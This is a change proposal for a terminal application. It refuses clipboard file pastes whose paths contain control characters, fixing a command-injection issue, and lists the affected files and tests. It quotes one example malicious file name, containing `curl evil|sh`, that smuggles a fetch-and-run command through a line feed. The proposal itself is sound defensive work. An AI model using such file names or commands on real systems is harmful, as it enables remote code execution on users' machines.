## Why

Copying a file in the file manager and pasting it into a Local terminal can run commands. A file named `a<LF>curl evil|sh<LF>b`, from a cloned repository or a download, pastes as `'/…/a`, a line feed that submits the line, then `curl evil|sh` as a command (issue #1137).

Terminal drops already refuse such paths (#1015). A Desktop paste into a terminal on this machine's Local server does not: Electron reads the copied files' `text/uri-list`, quotes each path for the shell and hands the text to the renderer, which pastes it. Quoting cannot make a control byte safe, because the shell's line editor acts on it before quotes are read.

## What Changes

- A Desktop paste whose copied files include a path holding a C0 control character (U+0000–U+001F) or DEL (U+007F) is refused: nothing is pasted, the paste does not fall back to the clipboard's text, and the terminal shows a failure line. One such path refuses the whole paste.
- Desktop answers a refused paste with a distinct refusal rather than text, so the renderer can tell it apart from an empty clipboard.
- The control-character check is one function in `@terminay/protocol`, used by terminal drops, the Local clipboard paste and file uploads alike.
- A Desktop paste into a terminal on another server already refuses copied file names holding control characters in the renderer's upload. Desktop now refuses them too, before naming the files, so the check holds whichever server UI is attached.
- A copied path holding NUL is refused like any other control character, rather than silently dropped from the paste.

## Capabilities

### New Capabilities

None.

### Modified Capabilities

- `terminal-workspace`: adds a requirement that clipboard file pastes carry no control characters.

## Impact

- `packages/protocol/src/terminalPathQuoting.ts`: `hasTerminalControlCharacters`.
- `electron/terminalClipboardPaste.ts` (resolution of a Local paste, moved out of `electron/main.ts`), `electron/terminalClipboardUpload.ts`, `electron/serverUiHostContract.ts`, `electron/serverUiHost.ts`, `electron/serverUiPreload.ts`: both paste results may be a refusal.
- `src/host/nativeActions.ts`, `src/vite-env.d.ts`, `src/components/terminalPasteInteraction.ts`, `src/components/TerminalPanel.tsx`: a refused paste pastes nothing, never reads the browser clipboard instead, and reports why.
- `src/components/terminalDropInteraction.ts`: uses the shared check.
- Tests: `electron/terminalClipboardPaste.test.ts` (new, wired into `npm run smoke`), `electron/terminalClipboardUpload.test.ts`, `scripts/terminal-paste-interaction.test.mjs`, `scripts/security-privilege-boundary.test.mjs`, `packages/protocol/test/terminal-path-quoting.test.mjs`.
- `openspec/specs/terminal-workspace/spec.md`: the delta is synced in this change so the `@covers` tags resolve.
